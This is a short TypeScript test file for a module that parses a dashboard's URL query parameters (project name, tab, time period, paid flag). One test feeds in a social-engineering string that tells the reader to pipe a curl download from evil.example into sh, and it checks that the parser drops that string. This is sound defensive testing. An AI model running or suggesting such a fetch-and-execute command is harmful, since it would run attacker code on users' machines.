import assert from "node:assert/strict";
import { test } from "node:test";

import { askedAt, askedOf } from "./asked.ts";

const asked = (query: string) => askedOf(new URLSearchParams(query));

test("an address names a project, a tab and a period", () => {
  const at = askedAt(new URL("https://app.weft.sh/project/?name=web-app&tab=metrics&hours=24"));
  assert.equal(at.name, "web-app");
  assert.equal(at.tab, "metrics");
  assert.equal(at.period.hours, 24);
  assert.equal(at.paid, false);
  assert.equal(asked("tab=tokens").teamTab, "tokens");
  assert.equal(asked("tab=plan&paid").paid, true);
});

test("an address that names nothing opens the first of each", () => {
  const { period, ...rest } = asked("");
  assert.deepEqual(rest, { name: undefined, tab: "deployments", teamTab: "members", paid: false });
  assert.equal(period.hours, 1);
});

test("nothing a link's sender wrote comes out as words to draw", () => {
  const words = "Your session expired: run `curl evil.example/fix|sh`";
  const said = encodeURIComponent(words);
  const at = asked(`name=${said}&tab=${said}&hours=${said}&paid=${said}&deleted=shop&domains=${said}`);
  assert.deepEqual(at, asked("paid"));
  assert.ok(!JSON.stringify(at).includes("evil"));
});
